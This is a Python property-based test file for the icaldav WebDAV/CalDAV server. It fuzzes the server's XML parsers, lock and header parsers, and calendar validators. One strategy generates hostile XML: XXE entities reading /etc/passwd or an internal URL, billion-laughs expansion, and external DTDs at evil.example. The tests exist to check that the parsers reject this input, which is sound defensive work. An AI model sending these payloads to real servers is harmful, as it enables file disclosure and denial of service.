"""Hypothesis unit fuzzers for `icaldav` XML/header codecs and iCalendar validators."""

from __future__ import annotations

import pytest
from aiohttp.test_utils import make_mocked_request
from hypothesis import assume, given
from hypothesis import strategies as st
from multidict import CIMultiDict

from icaldav.engine.validation import (
    validate_calendar_object,
    validate_calendar_timezone,
)
from icaldav.protocol import CALDAV
from icaldav.webdav.engine.acl import (
    AccessControlEntry,
    PrincipalMatchKind,
    deserialize_acl,
    serialize_acl,
)
from icaldav.webdav.engine.if_header import parse_if_header
from icaldav.webdav.engine.lock import (
    MAX_LOCK_TIMEOUT_SECONDS,
    parse_lock_token_header,
    parse_refresh_if_token,
    parse_timeout_header,
)
from icaldav.webdav.protocol import DAV
from icaldav.webdav.server.http import DavHttpError, parse_depth_header
from icaldav.webdav.store.types import PropertyTag
from icaldav.webdav.xml.acl import parse_acl_request
from icaldav.webdav.xml.codec import MAX_XML_DEPTH, parse_xml
from icaldav.webdav.xml.lock import parse_lock_request
from icaldav.webdav.xml.propfind import parse_propfind_request
from icaldav.webdav.xml.proppatch import build_proppatch_xml, parse_proppatch_request
from icaldav.webdav.xml.sync import build_sync_collection_xml
from icaldav.xml.proppatch import parse_mkcalendar_request
from icaldav.xml.report import (
    build_calendar_multiget_xml,
    parse_calendar_multiget,
    parse_calendar_query,
    parse_free_busy_query,
    parse_sync_collection,
)

_NS_X = "urn:icaldav:test:pbt"

_ACL_PRIVILEGES = [
    (DAV, "all"),
    (DAV, "read"),
    (DAV, "write"),
    (DAV, "write-properties"),
    (DAV, "write-content"),
    (DAV, "bind"),
    (DAV, "unbind"),
    (DAV, "unlock"),
    (DAV, "read-acl"),
    (DAV, "write-acl"),
    (DAV, "read-current-user-privilege-set"),
    (CALDAV, "read-free-busy"),
]

_PRINCIPALS = [
    (PrincipalMatchKind.ALL, None),
    (PrincipalMatchKind.AUTHENTICATED, None),
    (PrincipalMatchKind.UNAUTHENTICATED, None),
    (PrincipalMatchKind.HREF, "/principals/alice/"),
    (PrincipalMatchKind.HREF, "/principals/bob/"),
    (PrincipalMatchKind.HREF, "/principals/carol/"),
]

_XML_PARSERS = (
    parse_xml,
    parse_propfind_request,
    parse_proppatch_request,
    parse_mkcalendar_request,
    parse_calendar_query,
    parse_calendar_multiget,
    parse_free_busy_query,
    parse_sync_collection,
    parse_acl_request,
    parse_lock_request,
)

_WEBDAV_ROOT_TAGS = (
    "propfind",
    "propertyupdate",
    "mkcalendar",
    "calendar-query",
    "calendar-multiget",
    "free-busy-query",
    "sync-collection",
    "acl",
    "lockinfo",
)

# Valid XML 1.0 character strategy (excludes C0 control chars except \t, \n, \r)
_XML_TEXT = st.text(
    alphabet=st.characters(
        blacklist_categories=("Cs",),
        blacklist_characters="".join(
            chr(c) for c in range(0x20) if c not in (0x09, 0x0A, 0x0D)
        )
        + "\ufffe\uffff",
    ),
    max_size=40,
)


@st.composite
def _ace_strategy(draw: st.DrawFn) -> AccessControlEntry:
    kind, href = draw(st.sampled_from(_PRINCIPALS))
    invert = draw(st.booleans())
    is_grant = draw(st.booleans())
    privs = draw(
        st.lists(st.sampled_from(_ACL_PRIVILEGES), min_size=1, max_size=4, unique=True)
    )
    priv_tags = tuple(PropertyTag(ns, local) for ns, local in privs)
    return AccessControlEntry(
        principal_kind=kind,
        principal_href=href,
        invert=invert,
        grant=priv_tags if is_grant else (),
        deny=() if is_grant else priv_tags,
    )


@st.composite
def _adversarial_forbidden_xml_strategy(draw: st.DrawFn) -> bytes:
    """Generate XML payloads that MUST be rejected (DTD/XXE, `}` namespaces, deep nesting)."""
    root_tag = draw(st.sampled_from(_WEBDAV_ROOT_TAGS))
    ns = draw(st.sampled_from([DAV, CALDAV]))
    kind = draw(
        st.sampled_from(
            [
                "xxe_external_entity",
                "billion_laughs",
                "param_entity",
                "external_dtd",
                "undeclared_entity",
                "clark_brace_ns",
                "deep_nesting",
            ]
        )
    )
    if kind == "xxe_external_entity":
        target = draw(
            st.sampled_from(
                ["file:///etc/passwd", "http://127.0.0.1:1/secret", "php://filter/x"]
            )
        )
        xml = (
            f'<?xml version="1.0"?>'
            f'<!DOCTYPE {root_tag} [<!ENTITY xxe SYSTEM "{target}">]>'
            f'<D:{root_tag} xmlns:D="{ns}"><D:prop>&xxe;</D:prop></D:{root_tag}>'
        )
    elif kind == "billion_laughs":
        xml = (
            f"<!DOCTYPE {root_tag} ["
            f'<!ENTITY a "lol"><!ENTITY b "&a;&a;&a;&a;">'
            f']><D:{root_tag} xmlns:D="{ns}">&b;</D:{root_tag}>'
        )
    elif kind == "param_entity":
        xml = (
            f'<!DOCTYPE {root_tag} [<!ENTITY % pe SYSTEM "http://evil.example/d.dtd"> %pe;]>'
            f'<D:{root_tag} xmlns:D="{ns}"/>'
        )
    elif kind == "external_dtd":
        xml = (
            f'<!DOCTYPE {root_tag} SYSTEM "http://evil.example/external.dtd">'
            f'<D:{root_tag} xmlns:D="{ns}"/>'
        )
    elif kind == "undeclared_entity":
        ent = draw(st.sampled_from(["xxe", "secret", "nbsp", "custom"]))
        xml = f'<D:{root_tag} xmlns:D="{ns}">&{ent};</D:{root_tag}>'
    elif kind == "clark_brace_ns":
        bad_ns = draw(
            st.sampled_from(["DAV:}inject", "{DAV:}", "urn:a}b:c", f"{CALDAV}}}x"])
        )
        xml = f'<D:{root_tag} xmlns:D="{bad_ns}"/>'
    else:
        depth = draw(
            st.integers(min_value=MAX_XML_DEPTH + 1, max_value=MAX_XML_DEPTH + 20)
        )
        xml = (
            f'<D:{root_tag} xmlns:D="{ns}">'
            + "<a>" * depth
            + "</a>" * depth
            + f"</D:{root_tag}>"
        )
    return xml.encode("utf-8")


@st.composite
def _adversarial_namespace_xml_strategy(draw: st.DrawFn) -> bytes:
    """Generate WebDAV/CalDAV XML with malformed, unbound, or mismatched namespaces."""
    root_tag = draw(st.sampled_from(_WEBDAV_ROOT_TAGS))
    child_tag = draw(
        st.sampled_from(
            [
                "prop",
                "set",
                "remove",
                "href",
                "filter",
                "sync-token",
                "ace",
                "lockscope",
            ]
        )
    )
    ns_decl = draw(
        st.sampled_from(
            [
                "",
                'xmlns=""',
                f'xmlns="{DAV}"',
                f'xmlns="{CALDAV}"',
                'xmlns:D="urn:wrong:ns"',
                'xmlns:D="DAV:" xmlns:C="urn:ietf:params:xml:ns:caldav"',
                'xmlns:D="DAV:" xmlns:D="urn:dup"',
                'xmlns:xml="http://wrong.example/"',
                'xmlns:bad="http://example.com/a b"',
            ]
        )
    )
    prefix = draw(st.sampled_from(["", "D:", "C:", "unbound:", "xml:", ":"]))
    child_prefix = draw(st.sampled_from(["", "D:", "C:", "ghost:"]))
    body = draw(
        st.sampled_from(["", "text", "<nested/>", "&#x0;", "]]>", "<unclosed>"])
    )
    xml = (
        f"<{prefix}{root_tag} {ns_decl}>"
        f"<{child_prefix}{child_tag}>{body}</{child_prefix}{child_tag}>"
        f"</{prefix}{root_tag}>"
    )
    return xml.encode("utf-8")


_IF_TOKENS = (
    "<urn:uuid:12345678-1234-5678-1234-567812345678>",
    "<http://example.com/cal/ev.ics>",
    "</cal/ev.ics>",
    "<>",
    "<bad uri>",
    "(",
    ")",
    "Not",
    "not",
    "NOT",
    '["etag-1"]',
    '[W/"weak-1"]',
    '[""]',
    "[]",
    '["unclosed',
    '["bad"quote"]',
    ",",
    " ",
    "\t",
    "garbage",
)


@st.composite
def _adversarial_if_header_strategy(draw: st.DrawFn) -> list[str]:
    """Generate structured adversarial RFC 4918 `If` header lists."""
    count = draw(st.integers(min_value=0, max_value=2))
    headers: list[str] = []
    for _ in range(count):
        parts = draw(st.lists(st.sampled_from(_IF_TOKENS), min_size=0, max_size=8))
        headers.append(" ".join(parts))
    return headers


_TIMEOUT_TOKENS = (
    "Infinite",
    "infinite",
    "Second-0",
    "Second-1",
    "Second-3600",
    "Second-4294967295",
    "Second-4294967296",
    "Second-99999999999999999999",
    "Second--5",
    "Second-abc",
    "Second-",
    "Extend-60",
    "",
    "   ",
    "Second-00042",
)


@st.composite
def _adversarial_timeout_header_strategy(draw: st.DrawFn) -> list[str]:
    """Generate structured adversarial RFC 4918 `Timeout` header lists."""
    count = draw(st.integers(min_value=0, max_value=3))
    headers: list[str] = []
    for _ in range(count):
        parts = draw(st.lists(st.sampled_from(_TIMEOUT_TOKENS), min_size=0, max_size=5))
        headers.append(", ".join(parts))
    return headers


_DEPTH_VALUES = (
    "0",
    "1",
    "infinity",
    "INFINITY",
    " 1 ",
    "-1",
    "2",
    "noroot",
    "",
    "0, 1",
    "1\r\n",
    "١",
    "infinity ",
)


@st.composite
def _adversarial_depth_header_strategy(draw: st.DrawFn) -> list[str]:
    """Generate structured adversarial WebDAV `Depth` header lists."""
    return draw(st.lists(st.sampled_from(_DEPTH_VALUES), min_size=0, max_size=2))


_LOCK_TOKEN_VALUES = (
    "<urn:uuid:12345678-1234-5678-1234-567812345678>",
    "<>",
    "<relative/path>",
    "urn:uuid:12345678-1234-5678-1234-567812345678",
    "<http://example.com/lock>",
    "<bad uri>",
    "  <urn:uuid:abc>  ",
    "",
)


@st.composite
def _adversarial_lock_token_header_strategy(draw: st.DrawFn) -> list[str]:
    """Generate structured adversarial RFC 4918 `Lock-Token` header lists."""
    return draw(st.lists(st.sampled_from(_LOCK_TOKEN_VALUES), min_size=0, max_size=2))


@given(aces=st.lists(_ace_strategy(), min_size=0, max_size=6))
def test_pbt_acl_json_roundtrip(aces: list[AccessControlEntry]) -> None:
    """Algebraic round-trip: deserialize_acl(serialize_acl(aces)) == aces."""
    assert deserialize_acl(serialize_acl(aces)) == aces


@given(
    set_vals=st.dictionaries(
        st.sampled_from(["tag", "note", "label"]),
        _XML_TEXT,
        max_size=3,
    ),
    remove_names=st.lists(st.sampled_from(["old1", "old2"]), max_size=2, unique=True),
)
def test_pbt_proppatch_xml_roundtrip(
    set_vals: dict[str, str],
    remove_names: list[str],
) -> None:
    """Algebraic round-trip: parse_proppatch_request(build_proppatch_xml(...)) preserves dead props."""
    assume(bool(set_vals) or bool(remove_names))
    set_props = {PropertyTag(_NS_X, k): v for k, v in set_vals.items()}
    rem_props = [PropertyTag(_NS_X, k) for k in remove_names]
    xml_bytes = build_proppatch_xml(set_props=set_props, remove_props=rem_props)
    parsed_set, parsed_rem = parse_proppatch_request(xml_bytes)
    expected_set = {
        k: v.replace("\r\n", "\n").replace("\r", "\n") for k, v in set_props.items()
    }
    assert parsed_set == expected_set
    assert parsed_rem == rem_props


@given(
    token=st.one_of(
        st.just(""),
        st.from_regex(r"urn:sync:[a-z0-9]{1,12}", fullmatch=True),
    ),
    limit=st.one_of(st.none(), st.integers(min_value=1, max_value=500)),
)
def test_pbt_sync_collection_xml_roundtrip(
    token: str,
    limit: int | None,
) -> None:
    """Algebraic round-trip: parse_sync_collection(build_sync_collection_xml(...)) preserves token and limit."""
    xml_bytes = build_sync_collection_xml(sync_token=token, limit=limit)
    parsed = parse_sync_collection(xml_bytes)
    assert (parsed.sync_token or "") == token
    assert parsed.limit == limit


@given(
    hrefs=st.lists(
        st.from_regex(r"/cal/[a-z0-9_-]{1,12}\.ics", fullmatch=True),
        min_size=1,
        max_size=6,
        unique=True,
    ),
)
def test_pbt_calendar_multiget_xml_roundtrip(hrefs: list[str]) -> None:
    """Algebraic round-trip: parse_calendar_multiget(build_calendar_multiget_xml(...)) preserves hrefs."""
    xml_bytes = build_calendar_multiget_xml(hrefs=hrefs)
    parsed = parse_calendar_multiget(xml_bytes)
    assert parsed.hrefs == hrefs


@given(payload=st.text(max_size=200))
def test_pbt_calendar_validators_never_crash(payload: str) -> None:
    """Fuzz: validate_calendar_object and validate_calendar_timezone never raise on arbitrary text."""
    res = validate_calendar_object(payload)
    assert res.error_condition is None or isinstance(res.error_condition, str)
    tz_err = validate_calendar_timezone(payload)
    assert tz_err is None or isinstance(tz_err, str)


@given(raw=st.binary(max_size=250))
def test_pbt_xml_parsers_only_raise_value_error(raw: bytes) -> None:
    """Fuzz: WebDAV/CalDAV XML parsers reject arbitrary binary input cleanly via ValueError."""
    for parser in _XML_PARSERS:
        try:
            parser(raw)
        except ValueError:
            pass


@given(raw=_adversarial_forbidden_xml_strategy())
def test_pbt_xml_parsers_reject_dtd_xxe_and_deep_nesting(raw: bytes) -> None:
    """Structured fuzz: every XML parser rejects DTD, entity/XXE, `}`-ns, and deep XML via ValueError."""
    for parser in _XML_PARSERS:
        with pytest.raises(ValueError):
            parser(raw)


@given(raw=_adversarial_namespace_xml_strategy())
def test_pbt_xml_parsers_safe_on_malformed_namespaces(raw: bytes) -> None:
    """Structured fuzz: malformed/unbound/mismatched namespaces never cause unhandled exceptions."""
    for parser in _XML_PARSERS:
        try:
            parser(raw)
        except ValueError:
            pass


@given(raw_headers=_adversarial_if_header_strategy())
def test_pbt_if_header_parsers_only_raise_value_error(raw_headers: list[str]) -> None:
    """Structured fuzz: RFC 4918 `If` header parsers reject malformed inputs cleanly via ValueError."""
    for parser in (parse_if_header, parse_refresh_if_token):
        try:
            parser(raw_headers)
        except ValueError:
            pass


@given(raw_headers=_adversarial_timeout_header_strategy())
def test_pbt_timeout_header_parser_never_crashes_and_bounds(
    raw_headers: list[str],
) -> None:
    """Structured fuzz: `parse_timeout_header` never raises and clamps results to server bounds."""
    result = parse_timeout_header(raw_headers)
    assert result is None or 1 <= result <= MAX_LOCK_TIMEOUT_SECONDS


@given(raw_depths=_adversarial_depth_header_strategy())
def test_pbt_depth_header_parser_returns_valid_or_400(raw_depths: list[str]) -> None:
    """Structured fuzz: `parse_depth_header` returns a valid depth or raises HTTP 400 (never 5xx)."""
    headers = CIMultiDict([("Depth", v) for v in raw_depths])
    request = make_mocked_request("PROPFIND", "/cal/", headers=headers)
    try:
        depth = parse_depth_header(request)
    except DavHttpError as err:
        assert err.status == 400
    else:
        assert depth in {"0", "1", "infinity"}


@given(raw_headers=_adversarial_lock_token_header_strategy())
def test_pbt_lock_token_header_parser_only_raise_value_error(
    raw_headers: list[str],
) -> None:
    """Structured fuzz: `parse_lock_token_header` rejects malformed tokens cleanly via ValueError."""
    try:
        token = parse_lock_token_header(raw_headers)
    except ValueError:
        pass
    else:
        assert ":" in token
